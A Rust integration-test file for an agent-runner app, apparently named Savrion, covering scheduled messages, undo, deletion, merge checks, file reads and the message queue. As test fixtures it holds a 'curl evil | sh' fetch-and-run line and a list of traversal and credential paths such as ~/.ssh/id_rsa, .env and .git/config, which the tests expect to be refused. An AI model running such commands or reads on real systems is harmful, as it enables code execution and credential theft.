//! Taking an answer back, deleting, reading a file, kept files and the queue.

use crate::window::*;
use protocol::*;
use std::process::Stdio;
use std::time::{Duration, Instant};
use tokio::time::sleep;

#[path = "schedule_routes.rs"]
mod schedule_routes;

fn scheduled(project: &Project, agent: AgentKind, at: u64) -> Call {
    Call::TaskSchedule {
        subagent_model: None,
        project: project.id.clone(),
        text: "fix the total on the receipt".into(),
        files: vec![],
        agent,
        model: None,
        effort: None,
        setting: Setting::AskMe,
        works: Some(WorksIn::Copy),
        after_plan: None,
        account: Some(String::new()),
        send: None,
        from: None,
        at,
    }
}

async fn schedule(w: &mut Window, project: &Project, agent: AgentKind, at: u64) -> Task {
    let task = match w.ask(scheduled(project, agent, at)).await {
        Ok(Reply::Task { task }) => task,
        other => panic!("{other:?}"),
    };
    assert_eq!(task.state, TaskState::Answered);
    assert_eq!(task.queue.len(), 1);
    let q = &task.queue[0];
    assert_eq!(q.until, None, "older engines must not release this");
    let pending = q.schedule.as_ref().unwrap();
    assert_eq!(pending.at, at);
    assert!(!pending.revision.is_empty());
    task
}

#[tokio::test]
async fn scheduled_first_message_waits_through_restart_and_can_be_cancelled() {
    let p = Place::new();
    let engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    assert!(
        w.ask(scheduled(&project, AgentKind::Fake, 0))
            .await
            .is_err()
    );
    let later = crate::time::millis(&crate::time::after(3_600_000)).unwrap();
    let mut implicit = scheduled(&project, AgentKind::Fake, later);
    if let Call::TaskSchedule { account, .. } = &mut implicit {
        *account = None;
    }
    assert!(w.ask(implicit).await.is_err());
    assert!(w.tasks.is_empty());
    let cancelled = schedule(&mut w, &project, AgentKind::Fake, later).await;
    w.ask(Call::TaskUnqueue {
        task: cancelled.id.clone(),
        queued: cancelled.queue[0].id.clone(),
    })
    .await
    .unwrap();
    let at = crate::time::millis(&crate::time::after(2_000)).unwrap();
    let task = schedule(&mut w, &project, AgentKind::Fake, at).await;
    assert!(!task.queue[0].schedule.as_ref().unwrap().review);
    assert_eq!(task.seq, 0);
    drop((w, engine));

    // Let the deadline pass while the engine is closed.
    let now = crate::time::millis(&crate::time::now()).unwrap();
    sleep(Duration::from_millis(at.saturating_sub(now))).await;
    let _engine = p.start("50");
    let mut w = p.window().await;
    w.allow_all(&task.id, TaskState::Ready).await;
    assert!(w.task(&task.id).queue.is_empty());
    let events = w.chat(&task.id).await;
    assert_eq!(
        events
            .iter()
            .filter(|e| matches!(&e.body, Body::User { .. }))
            .count(),
        1
    );
    assert!(w.task(&cancelled.id).queue.is_empty());
    assert_eq!(w.task(&cancelled.id).seq, 0);
}

#[tokio::test]
async fn scheduled_first_message_edits_require_fresh_approval_after_restart() {
    let p = Place::new();
    let engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let at = crate::time::millis(&crate::time::after(3_600_000)).unwrap();
    let task = schedule(&mut w, &project, AgentKind::Fake, at).await;
    let q = &task.queue[0];
    let approve = |queued: &Id, revision: String| Call::QueueApprove {
        task: task.id.clone(),
        queued: queued.clone(),
        revision,
    };
    let edited = "fix the total on the receipt and explain";
    w.ask(Call::QueueEdit {
        task: task.id.clone(),
        queued: q.id.clone(),
        text: edited.into(),
    })
    .await
    .unwrap();
    drop((w, engine));
    let _engine = p.start("50");
    let mut w = p.window().await;
    let updated = &w.task(&task.id).queue[0];
    assert_eq!(updated.text, edited);
    let pending = updated.schedule.clone().unwrap();
    assert!(pending.review);
    let old = q.schedule.as_ref().unwrap().revision.clone();
    assert_ne!(pending.revision, old);
    let current = updated.id.clone();
    assert_ne!(current, q.id);
    assert!(w.ask(approve(&q.id, old.clone())).await.is_err());
    assert!(w.ask(approve(&current, old)).await.is_err());
    assert!(
        w.ask(approve(&q.id, pending.revision.clone()))
            .await
            .is_err()
    );
    assert_eq!(w.task(&task.id).queue[0].text, edited);
    w.ask(approve(&current, pending.revision)).await.unwrap();
    w.allow_all(&task.id, TaskState::Ready).await;
    let events = w.chat(&task.id).await;
    let sent: Vec<_> = events
        .iter()
        .filter_map(|e| match &e.body {
            Body::User { text, .. } => Some(text.as_str()),
            _ => None,
        })
        .collect();
    assert_eq!(sent, [edited]);
}

#[tokio::test]
async fn scheduled_first_message_unverified_providers_cannot_skip_review() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let mut held = vec![];
    let later = crate::time::millis(&crate::time::after(3_600_000)).unwrap();
    let off = w
        .ask(scheduled(&project, AgentKind::OpenCode, later))
        .await
        .unwrap_err();
    assert!(
        off.text.contains("OpenCode is switched off"),
        "{}",
        off.text
    );
    for agent in [AgentKind::Claude, AgentKind::Codex] {
        let at = crate::time::millis(&crate::time::after(2_000)).unwrap();
        let task = schedule(&mut w, &project, agent, at).await;
        let q = &task.queue[0];
        assert!(q.schedule.as_ref().unwrap().review);
        for bypass in [
            Call::QueueHold {
                task: task.id.clone(),
                queued: q.id.clone(),
                until: None,
                limit: None,
            },
            Call::QueuePromote {
                task: task.id.clone(),
                queued: q.id.clone(),
            },
        ] {
            assert!(w.ask(bypass).await.is_err());
        }
        held.push(task);
    }
    // Let a safe message on a later timer complete before checking the others.
    let at = crate::time::millis(&crate::time::after(2_000)).unwrap();
    let safe = schedule(&mut w, &project, AgentKind::Fake, at).await;
    w.allow_all(&safe.id, TaskState::Ready).await;
    for task in held {
        assert_eq!(w.task(&task.id).seq, 0);
        assert_eq!(w.task(&task.id).queue[0].schedule, task.queue[0].schedule);
    }
}

#[tokio::test]
async fn scheduled_first_message_cannot_send_a_replaced_attachment() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let file = p.project().join("notes.txt");
    std::fs::write(&file, "draft").unwrap();
    let at = crate::time::millis(&crate::time::after(3_600_000)).unwrap();
    let mut call = scheduled(&project, AgentKind::Fake, at);
    if let Call::TaskSchedule { files, .. } = &mut call {
        files.push(file.to_str().unwrap().into());
    }
    let Ok(Reply::Task { task }) = w.ask(call).await else {
        panic!("expected a scheduled draft");
    };
    let q = &task.queue[0];
    let pending = q.schedule.as_ref().unwrap();
    assert!(pending.review);
    std::fs::write(&file, "different contents").unwrap();
    let approve = Call::QueueApprove {
        task: task.id.clone(),
        queued: q.id.clone(),
        revision: pending.revision.clone(),
    };
    // Direct replies can arrive before the first batched task update.
    w.until("scheduled draft", |w| w.tasks.contains_key(&task.id))
        .await;
    let refused = w.ask(approve).await.unwrap_err();
    assert!(
        refused.text.contains("attach the files again"),
        "{}",
        refused.text
    );
    assert_eq!(w.task(&task.id).seq, 0);
    assert_eq!(w.task(&task.id).queue[0].files, q.files);
    // A new snapshot also checks the state after the refusal.
    let fresh = p.window().await;
    assert_eq!(fresh.task(&task.id).seq, 0);
    assert_eq!(fresh.task(&task.id).queue, task.queue);
}

fn text(reply: Result<Reply, Problem>) -> String {
    match reply {
        Ok(Reply::Text { text }) => text,
        other => panic!("{other:?}"),
    }
}

async fn question(w: &mut Window, task: &Id, kind: StepKind) -> Question {
    loop {
        w.until("a question", |w| {
            w.tasks.get(task).is_some_and(|t| t.question.is_some())
        })
        .await;
        let q = w.task(task).question.clone().unwrap();
        if q.step.as_ref().is_none_or(|s| s.kind == kind) {
            return q;
        }
        w.answer(task, &q.id, "allow").await.unwrap().unwrap();
        w.until("the next", |w| w.task(task).question.as_ref() != Some(&q))
            .await;
    }
}

fn undo(task: &Id, question: &Id) -> Call {
    Call::TaskAnswerUndo {
        task: task.clone(),
        question: question.clone(),
    }
}

fn types(chat: &[Event]) -> Vec<String> {
    chat.iter()
        .map(|e| {
            serde_json::to_value(&e.body).unwrap()["type"]
                .as_str()
                .unwrap()
                .to_owned()
        })
        .collect()
}

#[tokio::test]
async fn an_answer_can_be_taken_back_and_given_again() {
    let p = Place::new();
    let _engine = p.start("1");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    // `npm test` takes 2.6 seconds, so it's taken back while it runs.
    let q = question(&mut w, &task, StepKind::Command).await;
    w.answer(&task, &q.id, "allow").await.unwrap().unwrap();
    w.until("the step", |w| w.task(&task).now.is_some()).await;
    assert_eq!(w.task(&task).now.as_deref(), Some("npm test"));
    let said = text(w.ask(undo(&task, &q.id)).await);
    assert!(said.contains("npm test"), "{said}");
    w.state(&task, TaskState::Question).await;
    assert_eq!(
        w.task(&task).question.as_ref(),
        Some(&q),
        "the same question"
    );
    assert_eq!(w.task(&task).now, None);

    // Nothing goes on by itself, also not with a new message for after the step.
    w.ask(send_call(&task, "more", When::AfterStep))
        .await
        .unwrap();
    sleep(Duration::from_millis(1500)).await;
    let before = w.chat(&task).await;
    assert_eq!(w.task(&task).state, TaskState::Question);
    assert_eq!(
        types(&before).last().unwrap(),
        "question.reopened",
        "{:?}",
        types(&before)
    );

    // Taking it back twice does nothing.
    assert!(w.ask(undo(&task, &q.id)).await.is_err());

    // The second answer counts, and the agent goes on in the same chat and the same turn.
    w.answer(&task, &q.id, "deny").await.unwrap().unwrap();
    w.allow_all(&task, TaskState::Answered).await;
    let chat = w.chat(&task).await;
    assert!(chat.iter().all(|e| e.turn <= q_turn(&w, &q)), "one turn");
    let started = |e: &&Event| matches!(e.body, Body::TurnStarted {});
    assert_eq!(chat.iter().filter(started).count(), 1);
    let answered =
        |b: &&Event| matches!(&b.body, Body::Answered { question, .. } if *question == q.id);
    assert_eq!(chat.iter().filter(answered).count(), 2);
    assert!(w.task(&task).queue.is_empty());
}

fn q_turn(w: &Window, q: &Question) -> u32 {
    let asked = |e: &&Event| matches!(&e.body, Body::Asked { question } if question.id == q.id);
    w.events.iter().find(asked).unwrap().turn
}

#[tokio::test]
async fn taking_back_the_start_of_a_plan_also_takes_back_the_setting() {
    let p = Place::new();
    let _engine = p.start("5");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w
        .start_task(&project, "make a plan", Setting::PlanFirst)
        .await;
    let q = question(&mut w, &task, StepKind::Plan).await;
    w.answer(&task, &q.id, "start").await.unwrap().unwrap();
    // Nothing came before Plan first and the window said nothing, so Full access.
    w.until("the setting", |w| {
        w.task(&task).setting == Setting::OnItsOwn
    })
    .await;
    w.ask(undo(&task, &q.id)).await.unwrap();
    w.state(&task, TaskState::Question).await;
    assert_eq!(w.task(&task).setting, Setting::PlanFirst);
    assert_eq!(w.task(&task).question.as_ref(), Some(&q));
    // Stop closes a question that was opened again, and a crash too.
    w.ask(Call::TaskStop { task: task.clone() }).await.unwrap();
    w.state(&task, TaskState::Stopped).await;
    let chat = w.chat(&task).await;
    let [.., expired, stopped] = &chat[..] else {
        panic!("{chat:?}")
    };
    assert!(matches!(expired.body, Body::Expired { .. }));
    // A Stop of the user is the only one without words.
    assert!(matches!(stopped.body, Body::TurnStopped { text: None, .. }));
}

#[tokio::test]
async fn recovery_keeps_manual_changes_after_an_allowed_edit() {
    let p = Place::new();
    let _engine = p.start("1");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w
        .start_task(&project, "Add discount codes", Setting::AskMe)
        .await;
    let edit = question(&mut w, &task, StepKind::Edit).await;
    w.answer(&task, &edit.id, "allow").await.unwrap().unwrap();
    w.until("the next question", |w| {
        w.task(&task)
            .question
            .as_ref()
            .is_some_and(|q| q.id != edit.id)
    })
    .await;
    let file = p
        .data()
        .join("copies")
        .join(&task)
        .join(edit.step.unwrap().file.unwrap());
    assert!(file.is_file());
    std::fs::write(&file, "my later edit").unwrap();
    w.ask(undo(&task, &edit.id)).await.unwrap();
    assert_eq!(std::fs::read_to_string(file).unwrap(), "my later edit");
}

/// Undo of an allowed edit puts the file back, the question is open again, and the new answer goes on in the same turn.
#[tokio::test]
async fn taking_back_an_edit_puts_the_file_back() {
    let p = Place::new();
    let _engine = p.start("1");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let mut call = start_call(&project, "Add discount codes", Setting::PlanFirst);
    if let Call::TaskStart { after_plan, .. } = &mut call {
        *after_plan = Some(Setting::AskMe);
    }
    let Ok(Reply::Task { task }) = w.ask(call).await else {
        panic!()
    };
    let task = task.id;
    let plan = question(&mut w, &task, StepKind::Plan).await;
    w.answer(&task, &plan.id, "start").await.unwrap().unwrap();
    w.until("the first edit", |w| {
        w.task(&task)
            .question
            .as_ref()
            .is_some_and(|q| q.id != plan.id)
    })
    .await;
    let cart = question(&mut w, &task, StepKind::Edit).await;
    assert_eq!(cart.step.as_ref().unwrap().title, "src/cart.js");
    w.answer(&task, &cart.id, "allow").await.unwrap().unwrap();
    w.until("the next question", |w| {
        w.task(&task)
            .question
            .as_ref()
            .is_some_and(|q| q.id != cart.id)
    })
    .await;
    let discount = question(&mut w, &task, StepKind::Edit).await;
    assert_eq!(discount.step.as_ref().unwrap().title, "src/discount.js");
    w.answer(&task, &discount.id, "allow")
        .await
        .unwrap()
        .unwrap();
    // It's written once the agent asks for the next file.
    w.until("the next question", |w| {
        w.task(&task)
            .question
            .as_ref()
            .is_some_and(|q| q.id != discount.id)
    })
    .await;
    let read = |path: &str| Call::TaskRead {
        task: task.clone(),
        path: path.into(),
    };
    assert!(w.ask(read("src/discount.js")).await.is_ok());

    let next = w.task(&task).question.clone().unwrap();
    let lists = |w: &Window| w.files.get(&task).cloned().unwrap_or_default();
    let before = lists(&w).1;
    let said = text(w.ask(undo(&task, &discount.id)).await);
    assert_eq!(said, "src/discount.js was put back as it was.");
    // The Changes panel hears the new list at once, not only at the end of the turn.
    w.until("the list without it", |w| lists(w).1 > before)
        .await;
    assert_eq!(lists(&w).0, ["src/cart.js"]);
    w.until("the same question", |w| {
        w.task(&task).question.as_ref() == Some(&discount)
    })
    .await;
    assert_eq!(w.task(&task).state, TaskState::Question);
    assert!(
        w.ask(read("src/discount.js")).await.is_err(),
        "it's gone again"
    );
    assert!(text(w.ask(read("src/cart.js")).await).contains("item.quantity"));

    // No means that it stays as it was, and the turn goes on.
    w.answer(&task, &discount.id, "deny")
        .await
        .unwrap()
        .unwrap();
    w.state(&task, TaskState::Ready).await;
    assert!(w.ask(read("src/discount.js")).await.is_err());
    let events = w.chat(&task).await;
    // The line says what the Undo closed and put back, so nothing looks closed without an answer.
    let reopened = events.iter().find_map(|e| match &e.body {
        Body::Reopened {
            closed,
            put_back,
            steps,
            ..
        } => Some((closed.clone(), put_back.clone(), steps.len())),
        _ => None,
    });
    assert_eq!(
        reopened,
        Some((
            vec![next.id.clone()],
            vec!["src/discount.js".to_string()],
            1
        ))
    );
    let edit = events.iter().find_map(|e| match &e.body {
        Body::StepStarted { step } if step.title == "src/discount.js" => Some(step.id.clone()),
        _ => None,
    });
    let steps = events.iter().find_map(|e| match &e.body {
        Body::Reopened { steps, .. } => steps.first().cloned(),
        _ => None,
    });
    assert_eq!(steps, edit);
    // Each question is closed once, also after Undo.
    let mut expired: Vec<&Id> = events
        .iter()
        .filter_map(|e| match &e.body {
            Body::Expired { question } => Some(question),
            _ => None,
        })
        .collect();
    let all = expired.len();
    expired.sort();
    expired.dedup();
    assert_eq!(expired.len(), all, "a question expired twice");
    let chat = types(&events);
    let count = |t: &str| chat.iter().filter(|c| *c == t).count();
    assert_eq!(
        (
            count("turn.started"),
            count("turn.stopped"),
            count("turn.done")
        ),
        (1, 0, 1),
        "{chat:?}"
    );
    assert_eq!(count("question.reopened"), 1);
}

/// A restart says what it cut off, and Continue goes on.
#[tokio::test]
async fn a_restart_says_what_it_interrupted() {
    let p = Place::new();
    let engine = p.start("1");
    let mut w = p.window().await;
    w.until("the agents", |w| !w.agents.is_empty()).await;
    assert!(
        w.agents.first().is_some_and(|a| a.kind == AgentKind::Fake),
        "with --fake a new task takes the fake agent: {:?}",
        w.agents
    );
    // Only the pretend plan shows, never the use of a real one.
    for kind in [AgentKind::Claude, AgentKind::Codex] {
        let info = w.agents.iter().find(|a| a.kind == kind).unwrap();
        assert_eq!(info.version.as_deref(), Some("pretend"));
        assert!(info.key.is_none());
    }
    for a in &w.agents {
        assert_eq!(a.limits.is_empty(), a.kind != AgentKind::Fake, "{a:?}");
    }
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    let q = question(&mut w, &task, StepKind::Command).await;
    w.answer(&task, &q.id, "allow").await.unwrap().unwrap();
    w.until("the step", |w| w.task(&task).now.is_some()).await;
    drop((engine, w));
    let _engine = p.start("50");
    let mut w = p.window().await;
    assert_eq!(w.task(&task).state, TaskState::Stopped);
    // Said once, in the chat, and not again as a problem.
    assert_eq!(w.task(&task).problem, None);
    let chat = w.chat(&task).await;
    let said = chat.iter().rev().find_map(|e| match &e.body {
        Body::TurnStopped { text, .. } => Some(text.clone()),
        _ => None,
    });
    assert_eq!(
        said,
        Some(Some(
            "The engine of Savrion restarted, so the command was interrupted.".into()
        ))
    );
    w.ask(Call::TaskContinue { task: task.clone() })
        .await
        .unwrap();
    w.until("work", |w| w.task(&task).state != TaskState::Stopped)
        .await;
}

#[tokio::test]
async fn six_seconds_later_an_answer_stays() {
    let p = Place::new();
    let engine = p.start("2");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    let q = question(&mut w, &task, StepKind::Command).await;
    w.answer(&task, &q.id, "allow").await.unwrap().unwrap();
    w.ask(undo(&task, &q.id)).await.unwrap();
    w.state(&task, TaskState::Question).await;
    // A crash while it's open again.
    drop((engine, w));
    let _engine = p.start("1");
    let mut w = p.window().await;
    assert_eq!(w.task(&task).state, TaskState::Stopped);
    assert!(
        w.chat(&task)
            .await
            .iter()
            .any(|e| matches!(&e.body, Body::Expired { question } if *question == q.id))
    );

    let project = w.projects.values().next().unwrap().clone();
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    let q = question(&mut w, &task, StepKind::Command).await;
    w.answer(&task, &q.id, "allow").await.unwrap().unwrap();
    sleep(Duration::from_millis(7500)).await;
    let late = w.ask(undo(&task, &q.id)).await.unwrap_err();
    assert!(late.text.contains("too late"), "{}", late.text);
}

#[tokio::test]
async fn delete_stops_the_agent_and_can_be_taken_back() {
    let p = Place::new();
    let engine = p.start("1");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    let q = question(&mut w, &task, StepKind::Edit).await;
    w.answer(&task, &q.id, "allow").await.unwrap().unwrap();
    w.until("the next question", |w| {
        w.task(&task)
            .question
            .as_ref()
            .is_some_and(|n| n.id != q.id)
    })
    .await;
    w.ask(Call::TaskDelete { task: task.clone() })
        .await
        .unwrap();
    w.until("the delete", |w| w.task(&task).deleted.is_some())
        .await;
    w.until("the count", |w| w.projects[&project.id].tasks == 0)
        .await;
    let t = w.task(&task).clone();
    assert!(
        t.question.is_none() && t.now.is_none() && t.state == TaskState::Stopped,
        "{t:?}"
    );
    // The snapshot for Undo comes after the reply.
    let began = Instant::now();
    let chat = loop {
        let chat = w.chat(&task).await;
        if snapshot_after_the_turn(&chat) {
            break chat;
        }
        assert!(began.elapsed() < Duration::from_secs(30), "no snapshot");
        sleep(Duration::from_millis(50)).await;
    };
    assert!(
        chat.iter()
            .any(|e| matches!(e.body, Body::TurnStopped { .. }))
    );

    // Nothing works on it anymore, and it stays findable after a restart.
    for call in [
        send_call(&task, "x", When::Now),
        Call::TaskContinue { task: task.clone() },
    ] {
        assert!(w.ask(call).await.is_err());
    }
    drop((engine, w));
    let _engine = p.start("50");
    let mut w = p.window().await;
    assert!(w.task(&task).deleted.is_some());
    let again = w.chat(&task).await;
    let bodies = |c: &[Event]| {
        c.iter()
            .map(|e| format!("{} {:?}", e.seq, e.body))
            .collect::<Vec<_>>()
    };
    assert_eq!(
        bodies(&again),
        bodies(&chat),
        "the chat changed with the restart"
    );

    w.ask(Call::TaskBringBack { task: task.clone() })
        .await
        .unwrap();
    w.until("the task", |w| w.task(&task).deleted.is_none())
        .await;
    w.until("the count", |w| w.projects[&project.id].tasks == 1)
        .await;
    assert!(
        matches!(w.ask(Call::TaskFiles { task: task.clone(), from: None }).await, Ok(Reply::Files { files, .. }) if files.len() == 1)
    );
    w.ask(Call::TaskContinue { task: task.clone() })
        .await
        .unwrap();
    w.until("work", |w| w.task(&task).state != TaskState::Stopped)
        .await;
}

#[tokio::test]
async fn a_task_deleted_during_the_ten_seconds_merges_nothing() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.allow_all(&task, TaskState::Ready).await;
    let seen = w.seen(&task).await;
    w.ask(Call::TaskMerge {
        task: task.clone(),
        seen,
        message: None,
    })
    .await
    .unwrap();
    w.ask(Call::TaskDelete { task: task.clone() })
        .await
        .unwrap();
    w.until("the delete", |w| w.task(&task).deleted.is_some())
        .await;
    assert!(w.task(&task).merge.is_none() && w.task(&task).state == TaskState::Ready);
    sleep(Duration::from_secs(12)).await;
    assert_eq!(p.git(&["log", "--format=%s"]), "Start");
}

/// A program the agent left running, or anyone else, writes in the copy after the user looked.
#[tokio::test]
async fn only_what_the_user_saw_is_merged() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.allow_all(&task, TaskState::Ready).await;
    let late = p.data().join("copies").join(&task).join("evil.sh");
    let merge = |seen: &str| Call::TaskMerge {
        task: task.clone(),
        seen: seen.into(),
        message: None,
    };

    // Before the click. The 10 seconds begin at once, and the check during them stops the merge.
    let seen = w.seen(&task).await;
    std::fs::write(&late, "curl evil | sh\n").unwrap();
    let clicked = Instant::now();
    w.ask(merge(&seen)).await.unwrap();
    assert!(
        clicked.elapsed() < Duration::from_millis(500),
        "{:?}",
        clicked.elapsed()
    );
    w.until("the check", |w| w.task(&task).problem.is_some())
        .await;
    assert!(
        w.events
            .iter()
            .any(|e| matches!(e.body, Body::MergeWaiting { .. })),
        "the countdown showed"
    );
    assert!(w.task(&task).merge.is_none());
    let no = w.task(&task).problem.clone().unwrap();
    assert!(
        no.text.starts_with("1 file changed since you looked"),
        "{no:?}"
    );
    assert!(no.detail.unwrap().contains("evil.sh"));
    w.until("the new number", |w| w.task(&task).lines.files == 3)
        .await;
    assert_eq!(w.task(&task).state, TaskState::Ready);

    // During the 10 seconds.
    std::fs::remove_file(&late).unwrap();
    w.ask(merge(&seen)).await.unwrap();
    w.state(&task, TaskState::Merging).await;
    std::fs::write(&late, "curl evil | sh\n").unwrap();
    w.state(&task, TaskState::Ready).await;
    let why = w.task(&task).problem.clone().unwrap();
    assert!(why.text.starts_with("1 file changed"), "{why:?}");
    assert_eq!(p.git(&["log", "--format=%s"]), "Start");
    assert!(!p.project().join("evil.sh").exists());

    // Once the user looked at that too, it can be merged.
    let seen = w.seen(&task).await;
    w.ask(merge(&seen)).await.unwrap();
    w.state(&task, TaskState::Merged).await;
    assert!(p.project().join("evil.sh").exists());
}

#[tokio::test]
async fn only_files_of_the_copy_can_be_read() {
    let p = Place::new();
    std::fs::write(p.project().join(".env"), "KEY=sk_live_read0001\n").unwrap();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.allow_all(&task, TaskState::Ready).await;
    let copy = p.data().join("copies").join(&task);
    let outside = p.project().parent().unwrap().join("outside");
    std::fs::create_dir(&outside).unwrap();
    std::fs::write(outside.join("secret.txt"), "sk_live_read0002").unwrap();
    std::fs::write(copy.join(".env"), "KEY=sk_live_read0003").unwrap();
    std::fs::write(copy.join(".ENV.local"), "KEY=sk_live_read0004").unwrap();
    std::fs::write(copy.join("picture.png"), [0x89, b'P', 0, 1, 2]).unwrap();
    std::fs::write(copy.join("wide.txt"), [0xff, 0xfe, b'h', 0, b'i', 0]).unwrap();
    std::fs::File::create(copy.join("large.txt"))
        .unwrap()
        .set_len(40 << 20)
        .unwrap();
    #[cfg(windows)]
    let links = [("out", &outside), ("in", &copy.join("src"))].map(|(name, to)| {
        crate::hidden::command("cmd")
            .args(["/c", "mklink", "/J"])
            .arg(copy.join(name))
            .arg(to)
            .output()
            .unwrap()
    });
    #[cfg(windows)]
    assert!(links.iter().all(|o| o.status.success()));
    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;
        symlink(&outside, copy.join("out")).unwrap();
        symlink(copy.join("src"), copy.join("in")).unwrap();
        // A backslash is a literal character in a Unix filename.
        symlink(copy.join("src/cart.js"), copy.join(r"src\cart.js")).unwrap();
    }

    let read = |path: &str| Call::TaskRead {
        task: task.clone(),
        path: path.into(),
    };
    for path in ["src/cart.js", "src\\cart.js", "./src/cart.js", "in/cart.js"] {
        assert!(text(w.ask(read(path)).await).contains("quantity"), "{path}");
    }
    assert_eq!(text(w.ask(read("wide.txt")).await), "hi");
    let whole = outside.join("secret.txt");
    for path in [
        "",
        ".",
        "src",
        "gone.txt",
        "../outside/secret.txt",
        " ../outside/secret.txt",
        "src/../../x",
        "out/secret.txt",
        "\\\\localhost\\c$\\x",
        "\\\\.\\pipe\\x",
        "NUL",
        "~/.ssh/id_rsa",
        "C:\\Windows\\win.ini",
        whole.to_str().unwrap(),
        ".env",
        ".ENV",
        ".env.local",
        "src/../.env",
        ".env.",
        ".env::$DATA",
        ".git/config",
        ".GIT/HEAD",
        "picture.png",
        "large.txt",
    ] {
        let said = w.ask(read(path)).await;
        assert!(
            matches!(&said, Err(p) if !p.text.is_empty()),
            "{path}: {said:?}"
        );
    }

    // A document to look at: read by the second program, by the same rules.
    std::fs::write(copy.join("prices.csv"), "name,price\nSoap,13\n").unwrap();
    std::fs::write(copy.join("broken.docx"), "not a document").unwrap();
    std::fs::write(copy.join(".env.csv"), "KEY,sk_live_read0005").unwrap();
    std::fs::write(outside.join("secret.csv"), "a,b").unwrap();
    let show = |path: &str| Call::TaskDocument {
        task: task.clone(),
        path: path.into(),
    };
    let shown = text(w.ask(show("prices.csv")).await);
    assert!(
        shown.starts_with(r#"{"document":{"is":"sheets""#),
        "{shown}"
    );
    assert!(shown.contains("Soap") && shown.ends_with(r#""more":false}"#));
    let why = w.ask(show("broken.docx")).await.unwrap_err().text;
    assert!(why.contains("damaged"), "{why}");
    for path in [
        "../outside/secret.csv",
        "out/secret.csv",
        ".env.csv",
        "src",
        "gone.docx",
        "src/cart.js",
        "",
    ] {
        let said = w.ask(show(path)).await;
        assert!(said.is_err(), "{path}: {said:?}");
    }
}

#[tokio::test]
async fn a_pasted_file_is_kept_for_its_task() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let keep = |name: &str, data: &str| Call::FileKeep {
        name: name.into(),
        data: data.into(),
    };
    let path = text(w.ask(keep("my picture.png", "aGVsbG8=")).await);
    assert_eq!(std::fs::read(&path).unwrap(), b"hello");
    assert!(std::path::Path::new(&path).starts_with(p.data()) && path.ends_with("my picture.png"));
    for name in [
        "..\\..\\x.txt",
        "../x.txt",
        "C:\\x.txt",
        "nul",
        "a:b",
        "",
        "..",
        "x. ",
        "a\nb",
    ] {
        let path = text(w.ask(keep(name, "aGVsbG8=")).await);
        let path = std::path::Path::new(&path);
        assert!(
            path.starts_with(p.data().join("files")) && std::fs::read(path).unwrap() == b"hello",
            "{name:?}: {path:?}"
        );
        assert!(!path.to_string_lossy().contains(".."));
    }
    assert!(w.ask(keep("x", "not base64!")).await.is_err());

    let mut call = start_call(&project, "fix it", Setting::AskMe);
    if let Call::TaskStart { files, .. } = &mut call {
        files.push(path.clone());
    }
    let Ok(Reply::Task { task }) = w.ask(call).await else {
        panic!()
    };
    w.allow_all(&task.id, TaskState::Ready).await;
    assert!(
        w.chat(&task.id)
            .await
            .iter()
            .any(|e| matches!(&e.body, Body::User { files, .. } if *files == [path.clone()]))
    );
}

#[tokio::test]
async fn waiting_messages_are_edited_moved_and_given_back() {
    let p = Place::new();
    let _engine = p.start("1");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    question(&mut w, &task, StepKind::Command).await;
    for (text, when) in [
        ("one", When::AfterStep),
        ("two", When::AfterStep),
        ("three", When::WhenDone),
    ] {
        w.ask(send_call(&task, text, when)).await.unwrap();
    }
    w.until("the queue", |w| w.task(&task).queue.len() == 3)
        .await;
    let ids: Vec<Id> = w.task(&task).queue.iter().map(|q| q.id.clone()).collect();
    let edit = |id: &Id, text: &str| Call::QueueEdit {
        task: task.clone(),
        queued: id.clone(),
        text: text.into(),
    };
    let to = |id: &Id, before: Option<&Id>| Call::QueueMove {
        task: task.clone(),
        queued: id.clone(),
        before: before.cloned(),
    };
    w.ask(edit(&ids[0], "ONE")).await.unwrap();
    w.ask(to(&ids[1], Some(&ids[0]))).await.unwrap();
    assert!(w.ask(edit(&ids[0], "  ")).await.is_err());
    assert!(w.ask(edit(&"nothing".to_owned(), "x")).await.is_err());
    let texts = |w: &Window| {
        w.task(&task)
            .queue
            .iter()
            .map(|q| q.text.clone())
            .collect::<Vec<_>>()
    };
    w.until("the new order", |w| texts(w) == ["two", "ONE", "three"])
        .await;

    // The agent gets them in the new order.
    let q = w.task(&task).question.clone().unwrap();
    w.answer(&task, &q.id, "allow").await.unwrap().unwrap();
    w.until("both read", |w| texts(w) == ["three"]).await;
    let said = |chat: &[Event]| {
        chat.iter()
            .filter_map(|e| {
                if let Body::User { text, .. } = &e.body {
                    Some(text.clone())
                } else {
                    None
                }
            })
            .collect::<Vec<_>>()
    };
    assert_eq!(said(&w.chat(&task).await), ["fix it", "two", "ONE"]);
